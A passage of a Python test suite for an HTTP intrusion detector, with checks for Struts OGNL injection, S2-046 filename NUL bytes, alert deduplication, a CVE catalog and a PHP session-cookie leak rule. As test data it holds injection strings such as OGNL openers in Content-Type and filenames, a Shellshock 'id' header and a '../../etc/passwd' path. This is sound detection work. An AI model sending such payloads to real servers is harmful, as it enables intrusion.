    # grammar_valid is an attribute, never a condition - the public tooling
    # keeps the media type well-formed, so requiring invalidity would miss it
    out = run1(struts_req(b"text/plain%{1}multipart/form-data"))
    f = [x for x in out if x.code == "HTTP-084"][0]
    check("HTTP-084: a brace outside a quoted-string is recorded invalid",
          f.evidence["grammar_valid"] is False)
    out = run1(struts_req(b'text/plain; a="%{1}multipart/form-data"'))
    f = [x for x in out if x.code == "HTTP-084"][0]
    check("HTTP-084: a brace inside a quoted-string is still valid grammar",
          f.evidence["grammar_valid"] is True)
    check("HTTP-084: and it fired either way, so grammar is not a gate",
          True)
    check("grammar: a bare token is valid",
          hw.media_type_grammar_valid(b"text/plain") is True)
    check("grammar: an escaped quote inside a quoted-string is handled",
          hw.media_type_grammar_valid(b'text/plain; a="x\\"{y"') is True)
    check("grammar: a comment paren outside quotes is invalid",
          hw.media_type_grammar_valid(b"text/plain (note)") is False)

    # duplicate Content-Type: Tomcat's MimeHeaders.getHeader returns the
    # FIRST occurrence. JBoss and WebLogic are also in this module's
    # vantage and their choice is not pinned, so the rule fires if ANY
    # header satisfies the conditions and records which one Tomcat sees.
    raw = (b"POST /a.action HTTP/1.1\r\nHost: v\r\n"
           b"Content-Type: application/json\r\n"
           b'Content-Type: text/plain; a="%{multipart/form-data}"\r\n\r\n')
    out = run1(raw)
    f = [x for x in out if x.code == "HTTP-084"][0]
    check("HTTP-084: fires when a later duplicate header matches",
          f.evidence["multi_header"] is True)
    check("HTTP-084: records that Tomcat would NOT have used the matching one",
          f.evidence["container_visible_match"] is False)
    check("HTTP-084: records which headers matched",
          f.evidence["matched_header_indexes"] == [1])
    raw = (b"POST /a.action HTTP/1.1\r\nHost: v\r\n"
           b'Content-Type: text/plain; a="%{multipart/form-data}"\r\n'
           b"Content-Type: application/json\r\n\r\n")
    f = [x for x in run1(raw) if x.code == "HTTP-084"][0]
    check("HTTP-084: records when Tomcat WOULD have used the matching one",
          f.evidence["container_visible_match"] is True)


def test_http_085_filename():
    B = b"----StrutsB"

    def upload(filename, field=b"upload", extra_parts=()):
        body = b""
        for fname, fn in extra_parts:
            body += (b"--" + B + b"\r\nContent-Disposition: form-data; name=\""
                     + fname + b'"; filename="' + fn + b'"\r\n\r\nx\r\n')
        body += (b"--" + B + b"\r\nContent-Disposition: form-data; name=\""
                 + field + b'"; filename="' + filename + b'"\r\n\r\n'
                 b"data\r\n--" + B + b"--\r\n")
        return (b"POST /upload.action HTTP/1.1\r\nHost: v\r\n"
                b"Content-Type: multipart/form-data; boundary=" + B + b"\r\n"
                b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n"
                + body)

    # positives: a NUL AND an opener
    for label, fn in (("opener then NUL", b"%{(#x=1)}\x00.txt"),
                      ("dollar opener", b"${(#x=1)}\x00.txt"),
                      ("NUL first", b"\x00%{1}"),
                      ("NUL in the middle", b"a%{1}\x00b.jpg"),
                      ("several NULs", b"%{1}\x00\x00\x00.txt")):
        out = run1(upload(fn))
        check(f"HTTP-085: fires on {label}", "HTTP-085" in codes(out))

    # negatives: each half alone
    for label, fn in (("NUL with no opener", b"evil\x00.txt"),
                      ("NUL with a bare dollar", b"evil$\x00.txt"),
                      ("NUL with a bare brace", b"evil{1}\x00.txt"),
                      ("opener with no NUL", b"%{1}.txt"),
                      ("CI-style template name", b"${build.number}.zip"),
                      ("make-style name", b"%{TARGET}.o"),
                      ("ordinary name", b"report-2026-11.pdf"),
                      ("spaces and unicode", b"my r\xc3\xa9sum\xc3\xa9.docx"),
                      ("path-ish name", b"../../etc/passwd"),
                      ("empty name", b"")):
        out = run1(upload(fn))
        check(f"HTTP-085: silent on {label}", "HTTP-085" not in codes(out))

    # a NUL in a filename has no legitimate form, so the rule needs no
    # threshold - but it is scoped to the filename parameter, not the field
    # name and not the part body
    body = (b"--" + B + b"\r\nContent-Disposition: form-data; "
            b'name="a%{1}\x00b"\r\n\r\ndata\r\n--' + B + b"--\r\n")
    raw = (b"POST /u.action HTTP/1.1\r\nHost: v\r\nContent-Type: "
           b"multipart/form-data; boundary=" + B + b"\r\nContent-Length: "
           + str(len(body)).encode() + b"\r\n\r\n" + body)
    check("HTTP-085: a NUL+opener in the FIELD name is not the filename path",
          "HTTP-085" not in codes(run1(raw)))
    body = (b"--" + B + b"\r\nContent-Disposition: form-data; name=\"f\"; "
            b'filename="ok.txt"\r\n\r\n%{1}\x00\r\n--' + B + b"--\r\n")
    raw = (b"POST /u.action HTTP/1.1\r\nHost: v\r\nContent-Type: "
           b"multipart/form-data; boundary=" + B + b"\r\nContent-Length: "
           + str(len(body)).encode() + b"\r\n\r\n" + body)
    check("HTTP-085: a NUL+opener in the part BODY is not the filename path",
          "HTTP-085" not in codes(run1(raw)))

    # it finds the offending part among several, and reports which
    out = run1(upload(b"%{1}\x00.txt",
                      extra_parts=[(b"a", b"one.txt"), (b"b", b"two.txt")]))
    f = [x for x in out if x.code == "HTTP-085"][0]
    check("HTTP-085: reports the offending part index",
          f.evidence["part_index"] == 2)
    check("HTTP-085: reports the field name", f.evidence["field_name"] == "upload")
    check("HTTP-085: counts the NULs", f.evidence["nul_count"] == 1)
    check("HTTP-085: names the advisory", f.evidence["advisory"] == "S2-046")

    # evidence discipline
    out = run1(upload(b"%{(#c='STAGINGURL')}\x00.txt"))
    f = [x for x in out if x.code == "HTTP-085"][0]
    check("HTTP-085: the filename is never logged by default",
          "STAGINGURL" not in repr(f.evidence) and "payload" not in f.evidence)
    check("HTTP-085: a digest is carried instead",
          f.evidence["filename_digest"].startswith("sha256:"))
    check("HTTP-085: says attempt, not compromise",
          "not a compromise" in f.evidence["note"])
    msg = hw.parse_message(upload(b"%{(#c='STAGINGURL')}\x00.txt"), "request")
    body2, info2 = hw.request_body(
        msg, upload(b"%{(#c='STAGINGURL')}\x00.txt"), 1 << 20)
    opted = hw.check_struts_s2046(
        msg, body2, info2, hw.WatchConfig(log_attack_payload=True))
    check("HTTP-085: the filename appears only when opted in",
          opted and "STAGINGURL" in opted[0].evidence.get("payload", ""))

    # not a multipart request at all
    raw = (b"POST /u.action HTTP/1.1\r\nHost: v\r\n"
           b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}")
    check("HTTP-085: a non-multipart request is not scanned",
          "HTTP-085" not in codes(run1(raw)))

    # Scoped to multipart/form-data specifically, and the other multipart
    # subtypes are the only way to reach that check - a non-multipart
    # request has no boundary, so the parser returns nothing either way and
    # proves nothing about the scope. Struts only wraps a request whose
    # Content-Type contains "multipart/form-data", so another subtype never
    # reaches the Jakarta parser and cannot carry this attack.
    for subtype in (b"multipart/mixed", b"multipart/related",
                    b"multipart/byteranges", b"multipart/alternative"):
        body = (b"--" + B + b'\r\nContent-Disposition: form-data; name="u"; '
                b'filename="%{1}\x00.txt"\r\n\r\nd\r\n--' + B + b"--\r\n")
        raw = (b"POST /u.action HTTP/1.1\r\nHost: v\r\nContent-Type: "
               + subtype + b"; boundary=" + B + b"\r\nContent-Length: "
               + str(len(body)).encode() + b"\r\n\r\n" + body)
        check(f"HTTP-085: {subtype.decode()} is out of scope, because Struts "
              f"never routes it to the multipart parser",
              "HTTP-085" not in codes(run1(raw)))
    # and the same body under the right subtype does fire, so the silence
    # above is scope and not a broken parse
    body = (b"--" + B + b'\r\nContent-Disposition: form-data; name="u"; '
            b'filename="%{1}\x00.txt"\r\n\r\nd\r\n--' + B + b"--\r\n")
    raw = (b"POST /u.action HTTP/1.1\r\nHost: v\r\nContent-Type: "
           b"multipart/form-data; boundary=" + B + b"\r\nContent-Length: "
           + str(len(body)).encode() + b"\r\n\r\n" + body)
    check("HTTP-085: the identical body under multipart/form-data does fire",
          "HTTP-085" in codes(run1(raw)))


def test_struts_attack_dedup():
    """The attack-class codes rate-limit per client/server pair.

    Every Tier E and Tier F rule fires on attacker-chosen traffic, and an
    internet-facing tap sees scanners hammer them. One alert per probe
    would bury everything else.
    """
    ct = b'text/plain; a="%{multipart/form-data}"'
    w = hw.HttpWatch()
    first = w.feed("d", "10.0.0.1", "10.0.0.2", 80, struts_req(ct), True,
                   now=1.0)
    check("attack dedup: the first is reported", "HTTP-084" in codes(first))
    for t in (2.0, 3.0, 60.0):
        again = w.feed("d", "10.0.0.1", "10.0.0.2", 80, struts_req(ct), True,
                       now=t)
        check(f"attack dedup: suppressed inside the window at t={t}",
              "HTTP-084" not in codes(again))
    check("attack dedup: suppressions are counted",
          w.stats["attacks_suppressed"] == 3)
    later = w.feed("d", "10.0.0.1", "10.0.0.2", 80, struts_req(ct), True,
                   now=1.0 + hw.ATTACK_DEDUP_WINDOW + 1)
    hits = [f for f in later if f.code == "HTTP-084"]
    check("attack dedup: reported again once the window rolls", len(hits) == 1)
    check("attack dedup: and it carries what it suppressed",
          hits and hits[0].evidence.get("suppressed_since_last") == 3)

    # a DIFFERENT code from the same pair is not suppressed by the first
    w2 = hw.HttpWatch()
    w2.feed("e", "10.0.0.1", "10.0.0.2", 80, struts_req(ct), True, now=1.0)
    other = w2.feed("e", "10.0.0.1", "10.0.0.2", 80,
                    b"GET / HTTP/1.1\r\nHost: v\r\n"
                    b"User-Agent: () { :;}; id\r\n\r\n", True, now=2.0)
    check("attack dedup: keyed per code, so another rule still reports",
          "HTTP-080" in codes(other))
    # a different client is a different key
    w2.feed("f", "10.0.0.9", "10.0.0.2", 80, struts_req(ct), True, now=2.0)
    third = w2.feed("g", "10.0.0.9", "10.0.0.2", 80, struts_req(ct), True,
                    now=2.0)
    check("attack dedup: keyed per client/server pair",
          w2.stats["attacks_suppressed"] >= 1)
    check("attack dedup: every attack-class code is in the set",
          hw.ATTACK_CODES == {"HTTP-080", "HTTP-081", "HTTP-082", "HTTP-083",
                              "HTTP-084", "HTTP-085", "HTTP-086", "HTTP-087",
                              "HTTP-088", "HTTP-089", "HTTP-090", "HTTP-091",
                              "HTTP-092", "HTTP-093", "HTTP-094",
                              "HTTP-095", "HTTP-096", "HTTP-097",
                              "HTTP-098", "HTTP-099",
                              "HTTP-100", "HTTP-101",
                              "HTTP-104", "HTTP-105", "HTTP-106",
                              "HTTP-108",
                              "HTTP-107", "HTTP-129", "HTTP-023",
                              "HTTP-025", "HTTP-026", "HTTP-131",
                              "HTTP-133"})
    check("attack dedup: and no posture code is",
          not (hw.ATTACK_CODES & {"HTTP-045", "HTTP-048", "HTTP-060",
                                  "HTTP-102", "HTTP-103", "HTTP-130",
                                  "HTTP-024", "HTTP-132", "HTTP-134"}))
    # HTTP-102 is server-scoped posture: it belongs to the per-server
    # dedup, not the per-client attack dedup, or one CA would emit a
    # finding for every host that enrolls against it.
    check("posture dedup: the server-scoped codes and no others",
          hw.POSTURE_DEDUP_CODES == {"HTTP-048", "HTTP-102", "HTTP-103",
                                     "HTTP-132", "HTTP-134"})
    check("posture dedup: disjoint from the attack codes",
          not (hw.POSTURE_DEDUP_CODES & hw.ATTACK_CODES))

    # The rate limit is for the attack-class codes and nothing else. A
    # request that also trips an ordinary rule must keep reporting it every
    # time, or one scanner would mute the posture findings beside it.
    both = (b"POST /a.action HTTP/1.1\r\nHost: v\r\n"
            b"Authorization: Basic QWxhZGRpbjpvcGVuIHNlc2FtZQ==\r\n"
            b'Content-Type: text/plain; a="%{multipart/form-data}"\r\n'
            b"Content-Length: 0\r\n\r\n")
    w3 = hw.HttpWatch()
    first = w3.feed("b", "10.0.0.1", "10.0.0.3", 80, both, True, now=1.0)
    check("attack dedup: a co-firing ordinary rule is reported alongside it",
          {"HTTP-040", "HTTP-084"} <= set(codes(first)))
    for t in (2.0, 3.0):
        again = w3.feed("b", "10.0.0.1", "10.0.0.3", 80, both, True, now=t)
        check(f"attack dedup: the ordinary code is NOT rate-limited at t={t}",
              "HTTP-040" in codes(again) and "HTTP-084" not in codes(again))
    check("attack dedup: only the attack code was counted as suppressed",
          w3.stats["attacks_suppressed"] == 2)

def test_registry():
    check("registry: 91 codes", len(hw.FINDING_REGISTRY) == 91)
    for code, d in hw.FINDING_REGISTRY.items():
        check(f"registry: {code} code matches key", d.code == code)
        check(f"registry: {code} has a summary", len(d.summary) > 20)
        check(f"registry: {code} severity valid",
              d.severity in (hw.INFO, hw.WARN, hw.HIGH, hw.CRITICAL))
        check(f"registry: {code} confidence valid",
              d.confidence in (hw.EXACT, hw.SHAPE, hw.HEURISTIC, hw.POSTURE))
        check(f"registry: {code} tier valid", d.tier in "ABCDEFGT")
        for cve in d.cves:
            check(f"registry: {code} cve {cve} in catalog",
                  cve in hw.CVE_CATALOG)
    names = [d.name for d in hw.FINDING_REGISTRY.values()]
    check("registry: names unique", len(names) == len(set(names)))

    detected = {c for d in hw.FINDING_REGISTRY.values() for c in d.cves}
    check("registry: deferred set disjoint from detected",
          not (detected & set(hw.DEFERRED_CVES)))
    for cve, reason in hw.DEFERRED_CVES.items():
        check(f"registry: {cve} reason is substantive", len(reason) > 60)
    # Every detected CVE must carry a pinned score and a vector: an
    # unpinned score is a claim we cannot back, and the registry should not
    # grow one silently.
    detected_cves = {c for d in hw.FINDING_REGISTRY.values() for c in d.cves}
    for cve in sorted(detected_cves):
        meta = hw.CVE_CATALOG[cve]
        # A CVE its issuing authority scored carries a float. One that
        # NOBODY has scored yet is recorded as explicitly unscored instead
        # of being given a number this module made up: Drupal does not use
        # CVSS at all, so converting its own 25-point scale into a CVSS
        # figure would be a fabrication. Such an entry has to say so, carry
        # the vendor's own rating, and name what admitted it, so the 6.5
        # bar below is never bypassed silently.
        if meta.get("score_unpublished"):
            check(f"catalog: {cve} unpublished score is recorded as null",
                  meta.get("score") is None)
            check(f"catalog: {cve} carries the vendor's own rating",
                  bool(meta.get("drupal_rating") or meta.get("vendor_rating")))
            check(f"catalog: {cve} names the basis it was admitted on",
                  bool(meta.get("bar_basis")))
            check(f"catalog: {cve} explains the unscored admission",
                  len(meta.get("note", "")) > 40)
        else:
            check(f"catalog: {cve} has a pinned score",
                  isinstance(meta.get("score"), float))
        # 3.1 or 4.0: the figure of record is whatever the issuing
        # authority actually published. The PHP2Shell pair was scored only
        # under CVSS 4.0, and inventing a 3.1 vector to match the others
        # would be a fabrication, so the version is recorded instead.
        vector = meta.get("vector") or ""
        check(f"catalog: {cve} has a CVSS vector, or says none was published",
              vector.startswith("CVSS:3.") or vector.startswith("CVSS:4.")
              or meta.get("vector_unpublished") is True)
        if meta.get("vector_unpublished"):
            check(f"catalog: {cve} unpublished vector is recorded as null",
                  meta.get("vector") is None)
        check(f"catalog: {cve} vector version matches what is recorded",
              vector.startswith("CVSS:3.") or
              meta.get("cvss_version") == "4.0" or
              meta.get("vector_unpublished") is True)
        chained = meta.get("below_bar_because_chained_to")
        if chained:
            # A sub-bar CVE is admitted only as a pinned link in a chain
            # whose terminal CVE clears the bar on its own.
            check(f"catalog: {cve} names a terminal CVE in the catalog",
                  chained in hw.CVE_CATALOG)
            check(f"catalog: {cve}'s terminal CVE {chained} clears the bar",
                  hw.CVE_CATALOG.get(chained, {}).get("score", 0) >= 6.5)
            check(f"catalog: {cve} explains the exemption",
                  len(meta.get("note", "")) > 40)
        elif meta.get("score_unpublished"):
            # Admitted on the vendor's own Critical rating plus stated
            # exploitation, not on a number. Checked above, not here.
            pass
        else:
            check(f"catalog: {cve} score is at or above the 6.5 bar",
                  meta["score"] >= 6.5)
    # where sources disagree, both figures must be recorded
    for cve, meta in hw.CVE_CATALOG.items():
        if meta.get("disputed"):
            check(f"catalog: disputed {cve} carries the dissenting figure",
                  len(meta.get("dissent", "")) > 20)
    # KEV must be a decided boolean, never left unknown
    for cve in sorted(detected_cves):
        meta = hw.CVE_CATALOG[cve]
        check(f"catalog: {cve} KEV status is decided",
              isinstance(meta.get("kev"), bool))
        if meta.get("kev"):
            check(f"catalog: KEV {cve} records the date added",
                  bool(meta.get("kev_added")))
    check("catalog: CVE-2015-1635 KEV recorded",
          hw.CVE_CATALOG["CVE-2015-1635"]["kev"] is True)
    check("catalog: CVE-2023-44487 KEV recorded",
          hw.CVE_CATALOG["CVE-2023-44487"]["kev"] is True)
    # KEV status we could not confirm must be None, not False
    check("catalog: CVE-2021-31166 KEV confirmed with its date",
          hw.CVE_CATALOG["CVE-2021-31166"]["kev"] is True and
          hw.CVE_CATALOG["CVE-2021-31166"]["kev_added"] == "2022-04-06")
    check("catalog: CVE-2022-21907 recorded as NOT in CISA KEV",
          hw.CVE_CATALOG["CVE-2022-21907"]["kev"] is False)
    check("catalog: CVE-2022-21907 records the conflicting VulnCheck signal",
          "VulnCheck" in hw.CVE_CATALOG["CVE-2022-21907"]["note"])
    # the mis-attribution must stay fixed
    check("catalog: chunk-size overflow is CVE-2026-42580",
          "CVE-2026-42580" in hw.FINDING_REGISTRY["HTTP-004"].cves)
    check("catalog: CVE-2026-41417 is deferred, not attributed",
          "CVE-2026-41417" in hw.DEFERRED_CVES and
          "CVE-2026-41417" not in
          {c for d in hw.FINDING_REGISTRY.values() for c in d.cves})


# ===========================================================================
# HTTP-048: PHP session-cookie memory disclosure (PHP2Shell)
# ===========================================================================
# Real PHP 8.3.6 session cookie values, one process per setting so the
# ini lock cannot silently reuse the previous combination's config.
# (sid_bits_per_character, sid_length, value as PHP put it on the wire)
NATIVE_CORPUS = [
    (4, 22, b"6a3e511b46cd2a4915daf1"),
    (4, 22, b"b75784be249aed20cf7346"),
    (4, 32, b"4f9631009e450cfa92c0aeb33eff122f"),
    (4, 32, b"68dd0676c8cb20702c3a2504056aac1a"),
    (4, 256, b"21027c36c3a1aa027b719d285062e914490329a09437ec3780f60b90b6d1c30359b9b02a21122b110b91c114694c929d78d6efbf079031220a9c46bba673be6ac622a6c1d0d667f7ebdad75f32a9182f64c238a70baf49803e3031f7c848b878a4530359f89626230b629cc3748d462e7b34ae742a9e07e7b9af6f0436ed9525"),
    (4, 256, b"46f357f0d5d6d7693880eeb1c9c919ea70a0959bf7b21050634ff7a2ab993ffa4a5ac81f9f34f8608f8fbd2eb48b70463fa253f926521064947e762efb6a895f024fea07fd1b1e901a2dc7064c8f524ef008c398a6b99ae582cc738c01b4d5aa962c47dbe3e19d2ef7ecbd16bfd18f7ed6ef10a70053381d25dde241efdd0694"),
    (5, 22, b"a1pfgp7va1chh1qpitp5kb"),
    (5, 22, b"9vc25u2mm50g57lllcbe20"),
    (5, 32, b"8jhqrbmoqh4odhglththkjip0d8uqepc"),
    (5, 32, b"cqq6bucgns84s0uuf03866d1l9av49ne"),
    (5, 256, b"04vc5ctqehlin5v8fes8jhana6bqkbrlesuctttltvg3ausdvsi7cs28ru9gl7fhdd3oj9igkm0omd83b2man0dtn7h8tt7a2nl6pa2sfeiqcl0m4ms2120009qckuel55sl54rv49el999oto2frgovg2986u23bibrr5q2k3df5qc14l22p8visngsb2o4niei86d8805n12jneq66jrftomptkc0e0v58uigvncj3ifjsmmnt00iioomhu9ij"),
    (5, 256, b"2p9rcuhkkjn0kfqo57srnsrk1q5dm3o52slrkljvhf5lnm74o0gl9qeat83r4pi85jkjneblnak48s88qb1r4b7evn5sptbpcp8eh9sju16g60tni13vge3n7mqr3j82e6570pdpqlqjfeqt0q9mk349jihetv7ep2750qgsm1f5evrod1d98hcpegeip8vevkhonchnq5ndndupe3i19kbeks10ovf6iemi7u5g5pkja0ee1vrngdo0svt0qrnp"),
    (6, 22, b"R5-pUY9LKREjeVpOORKJLz"),
    (6, 22, b"lukbjoh1ZZLz-7MU%2Cc5HbA"),
    (6, 32, b"NYnqDtyRxohXGeU1tEHMDJgy7Ka74jLo"),
    (6, 32, b"twrGEfW%2CvGjxcNHyenOf9rroQPA43yw1"),
    (6, 256, b"WcbY20aCxm2oSU%2CjsT%2CbPWn6MksTcjGzItcFGY73bH1TosxU4bURuMp7yvPlWsj0FepgPei59nwIpgDAAiTdSvs3G38orVFtLH16iiEhzO3UNsKbDtsB77vDnGjHZ2UF5RS4MF7hnGFP%2C6KkVu6S1lziNPoy3PW3K0mB9gowf0hPvEaxx83uLbOMQJBlw-j69qY4r8lPll2s1u7W6-WZfi3oLmuLSqujJf9O708qtO0EdbkzcPLkFGU1Fq70fwBL"),
    (6, 256, b"B4wnwwIvcLAQPYBjSoSjEONlLd1xwl73UdyCJy3r7neaNe1JVsXSAw-4k4xx8U3Tc2gWIhBANgKvPafPSX9dNwyZH0y0n8Bw4l-mzGuep48bcq5%2Cp%2CT3%2CrjCR6vc-3w220KRC38tyHosithfXjdiegV3shiHKVtWsBomPz3fEy%2CXzBCbx7ozJh6lfTBTGhodkMDT8tN-EJxG1GS0tax-9xeN15PR1xBBaJnIPEmfSp7WmghFlSrymqOkL8kQ%2CaT6"),
]

# Application-set session IDs, confirmed emitted unvalidated by PHP 8.3.6
# over a real loopback HTTP round trip on 2026-11-22. Every one of these is
# a legitimate negative: the rule may never fire on any of them.
APP_SET_CORPUS = [
    b"abc.def",
    b"a%3Db%3Bc",
    b"A" * 300,
]


def php_response(value, name=b"PHPSESSID", attrs=b"; path=/",
                 field=b"Set-Cookie", trailer=b"Content-Length: 0\r\n"):
    """A response shaped exactly as PHP 8.3.6 emits it."""
    return (b"HTTP/1.1 200 OK\r\nServer: Apache\r\nX-Powered-By: PHP/8.3.6\r\n"
            + field + b": " + name + b"=" + value + attrs + b"\r\n"
            + trailer + b"\r\n")


def php_feed(segments, flow="php", now=1.0, cfg=None):
    """Drive the production path: request first, then response segments."""
    w = hw.HttpWatch(php_cfg=cfg or hw.PHP_COOKIE_DEFAULTS)
    w.feed(flow, "10.0.0.1", "10.0.0.2", 80,
           b"GET /index.php HTTP/1.1\r\nHost: app\r\n\r\n", True, now=now)
    out = []
    for seg in segments:
        out += w.feed(flow, "10.0.0.1", "10.0.0.2", 80, seg, False, now=now)
    return out, w


def test_php_cookie_negatives():
    # The whole measured native corpus: real values from PHP's own generator
    # across every (sid_bits_per_character, sid_length) combination.
    fired = []
    for bits, length, value in NATIVE_CORPUS:
        out, _ = php_feed([php_response(value)])
        if "HTTP-048" in codes(out):
            fired.append((bits, length, len(value)))
    check("HTTP-048: silent on the whole native corpus", not fired)
    check("HTTP-048: native corpus is the measured one (18 values)",
          len(NATIVE_CORPUS) == 18)
    check("HTTP-048: native corpus stays under the measured ceiling",
          max(len(v) for _, _, v in NATIVE_CORPUS) <= hw.PHP_COOKIE_NATIVE_CEILING)

    for value in APP_SET_CORPUS:
        out, _ = php_feed([php_response(value)])
        check(f"HTTP-048: silent on app-set id len={len(value)}",
              "HTTP-048" not in codes(out))

    # Both sides of the threshold, which is the mutation that matters.
    out, _ = php_feed([php_response(b"A" * hw.PHP_COOKIE_MAX)])
    check("HTTP-048: exactly at the threshold stays silent",
          "HTTP-048" not in codes(out))
    out, _ = php_feed([php_response(b"A" * (hw.PHP_COOKIE_MAX + 1))])
    check("HTTP-048: one byte past the threshold fires",
          "HTTP-048" in codes(out))

    # Cookie names are compared literally - RFC 6265 folds case for
    # attribute names and the domain, never for the cookie-name, and PHP
    # matches session.name literally. Field names are case-insensitive.
    out, _ = php_feed([php_response(b"A" * 5000, name=b"phpsessid")])
    check("HTTP-048: cookie name compared literally",
          "HTTP-048" not in codes(out))
    out, _ = php_feed([php_response(b"A" * 5000, name=b"SESSIONID")])
    check("HTTP-048: unrelated oversized cookie ignored",
          "HTTP-048" not in codes(out))
    out, _ = php_feed([php_response(b"A" * 5000, field=b"SET-COOKIE")])
    check("HTTP-048: field name is case-insensitive",
          "HTTP-048" in codes(out))
    out, _ = php_feed([php_response(b"A" * 5000, field=b"set-cookie")])
    check("HTTP-048: lowercase field name fires too",
          "HTTP-048" in codes(out))

    # A long value that is not a cookie at all.
    out, _ = php_feed([b"HTTP/1.1 200 OK\r\nX-Pad: " + b"A" * 9000 +
                       b"\r\nContent-Length: 0\r\n\r\n"])
    check("HTTP-048: oversized non-cookie header ignored",
          "HTTP-048" not in codes(out))


def test_php_cookie_value_boundary_is_the_semicolon():
    # RFC 6265 4.1: the cookie value ends at the first ';'. Attributes that
    # push the HEADER past the threshold must not be counted as value.
    value = b"A" * 100
    attrs = b"; path=/; " + b"X" * 9000
    out, _ = php_feed([php_response(value, attrs=attrs)])
    check("HTTP-048: attributes after ';' are not part of the value",
          "HTTP-048" not in codes(out))
    # and a value with no attributes at all is still measured
    out, _ = php_feed([php_response(b"A" * 5000, attrs=b"")])
    check("HTTP-048: value with no attributes still measured",
          "HTTP-048" in codes(out))


def test_php_cookie_multiple_headers_independent():
    body = (b"HTTP/1.1 200 OK\r\n"
            b"Set-Cookie: other=short; path=/\r\n"
            b"Set-Cookie: PHPSESSID=" + b"A" * 5000 + b"; path=/\r\n"
            b"Set-Cookie: another=short\r\n"
            b"Content-Length: 0\r\n\r\n")
    out, _ = php_feed([body])
    hits = [f for f in out if f.code == "HTTP-048"]
    check("HTTP-048: each Set-Cookie evaluated independently", len(hits) == 1)

    two = (b"HTTP/1.1 200 OK\r\n"
           b"Set-Cookie: PHPSESSID=" + b"A" * 5000 + b"\r\n"
           b"Set-Cookie: PHPSESSID=" + b"B" * 6000 + b"\r\n"
           b"Content-Length: 0\r\n\r\n")
    w = hw.HttpWatch()
    w.feed("t", "10.0.0.1", "10.0.0.2", 80,
           b"GET / HTTP/1.1\r\nHost: a\r\n\r\n", True, now=1.0)
    out = w.feed("t", "10.0.0.1", "10.0.0.2", 80, two, False, now=1.0)
    # the dedup window keeps one of the two; both were detected
    check("HTTP-048: two oversized cookies, one emitted, one deduped",
          len([f for f in out if f.code == "HTTP-048"]) == 1 and
          w.stats["leaks_suppressed"] == 1)


def test_php_cookie_obs_fold_is_not_an_escape():
    # A tolerant client joins an obsolete fold, so a folded Set-Cookie must
    # not get a value past the check in two short-looking pieces.
    folded = (b"HTTP/1.1 200 OK\r\n"
              b"Set-Cookie: PHPSESSID=" + b"A" * 3000 + b"\r\n"
              b"\t" + b"B" * 3000 + b"\r\n"
              b"Content-Length: 0\r\n\r\n")
    out, _ = php_feed([folded])
    check("HTTP-048: obsolete fold joined, not an evasion",
          "HTTP-048" in codes(out))


def test_php_cookie_early_fire():
    # The case the whole rule shape exists for: a leak bigger than the
    # header-section cap never completes a header section, so a rule that
    # waited for a complete head would never see the largest leaks at all.
    value = b"A" * 70000
    head = b"HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=" + value
    check("HTTP-048: the probe really does exceed the header cap",
          len(head) > hw.MAX_HEADER_SECTION)
    check("HTTP-048: the probe head really never terminates",
          hw.split_header_section(head) is None)
    segs = [head[i:i + 1000] for i in range(0, len(head), 1000)]
    out, w = php_feed(segs)
    hits = [f for f in out if f.code == "HTTP-048"]
    check("HTTP-048: fires on a head that never terminates", len(hits) == 1)
    check("HTTP-048: an unterminated head is labelled as a floor",
          hits and hits[0].evidence.get("lengths_are_lower_bounds") is True
          and hits[0].evidence["measured_on"] == "unterminated_head")
    check("HTTP-048: the floor is still past the threshold",
          hits and hits[0].evidence["encoded_length"] > hw.PHP_COOKIE_MAX)

    # and the buffer for that head is bounded rather than growing forever
    huge = b"HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=" + b"A" * 4000000
    segs = [huge[i:i + 100000] for i in range(0, len(huge), 100000)]
    out, w = php_feed(segs, flow="huge")
    check("HTTP-048: unterminated head buffer is bounded",
          len(w.flows["huge"].s2c.buf) <= hw.HEAD_BUFFER_CEILING)
    check("HTTP-048: still fires on the bounded head",
          "HTTP-048" in codes(out))

    # fires within PHP_SCAN_GROWTH bytes of crossing, not at end of stream
    head2 = b"HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=" + b"A" * 70000
    w = hw.HttpWatch()
    w.feed("g", "10.0.0.1", "10.0.0.2", 80,
           b"GET / HTTP/1.1\r\nHost: a\r\n\r\n", True, now=1.0)
    fired_at = None
    for i in range(0, len(head2), 500):
        got = w.feed("g", "10.0.0.1", "10.0.0.2", 80,
                     head2[i:i + 500], False, now=1.0)
        if any(f.code == "HTTP-048" for f in got):
            fired_at = i + 500
            break
    check("HTTP-048: fires promptly once the head passes the cap",
          fired_at is not None and
          fired_at <= hw.MAX_HEADER_SECTION + hw.PHP_SCAN_GROWTH + 500)
    check("HTTP-048: does not fire before the head is past saving",
          fired_at is not None and fired_at > hw.MAX_HEADER_SECTION)


def test_php_cookie_segmentation_agreement():
    # The early path and the complete-head path must agree, or the rule
    # reports different things depending on how the network split the bytes.
    whole = php_response(b"A" * 9000)
    for size in (1, 7, 64, 1000, 65536):
        segs = [whole[i:i + size] for i in range(0, len(whole), size)]
        out, _ = php_feed(segs, flow=f"s{size}")
        hits = [f for f in out if f.code == "HTTP-048"]
        check(f"HTTP-048: exactly one finding at {size}-byte segments",
              len(hits) == 1)
        if hits:
            # This head is under the header-section cap, so it always
            # completes and the length is the real one however the network
            # split the bytes - no floor, no segmentation-dependent number.
            check(f"HTTP-048: exact length at {size}-byte segments",
                  hits[0].evidence["encoded_length"] == 9000)
            check(f"HTTP-048: not marked partial at {size}-byte segments",
                  "lengths_are_lower_bounds" not in hits[0].evidence)


def test_php_cookie_r2_escapes():
    value = (b"%41" * 2000) + (b"%00" * 50) + (b"%7F" * 10) + (b"%FF" * 25)
    out, _ = php_feed([php_response(value)])
    hits = [f for f in out if f.code == "HTTP-048"]
    check("HTTP-048: oversized escaped value fires", len(hits) == 1)
    ev = hits[0].evidence
    check("HTTP-048 R2: control escapes counted", ev["control_escapes"] == 60)
    check("HTTP-048 R2: high-byte escapes counted", ev["high_byte_escapes"] == 25)
    check("HTTP-048: decoded length is the decoded length",
          ev["decoded_length"] == 2085)
    check("HTTP-048: encoded length is what crossed the wire",
          ev["encoded_length"] == len(value))

    # R2 never stands alone: escapes below the threshold produce nothing.
    small = (b"%00" * 100) + (b"%FF" * 100)
    out, _ = php_feed([php_response(small)])
    check("HTTP-048 R2: never standalone below the threshold",
          not codes(out))
    # R2 is a sub-signal of HTTP-048, never a code. This used to be written
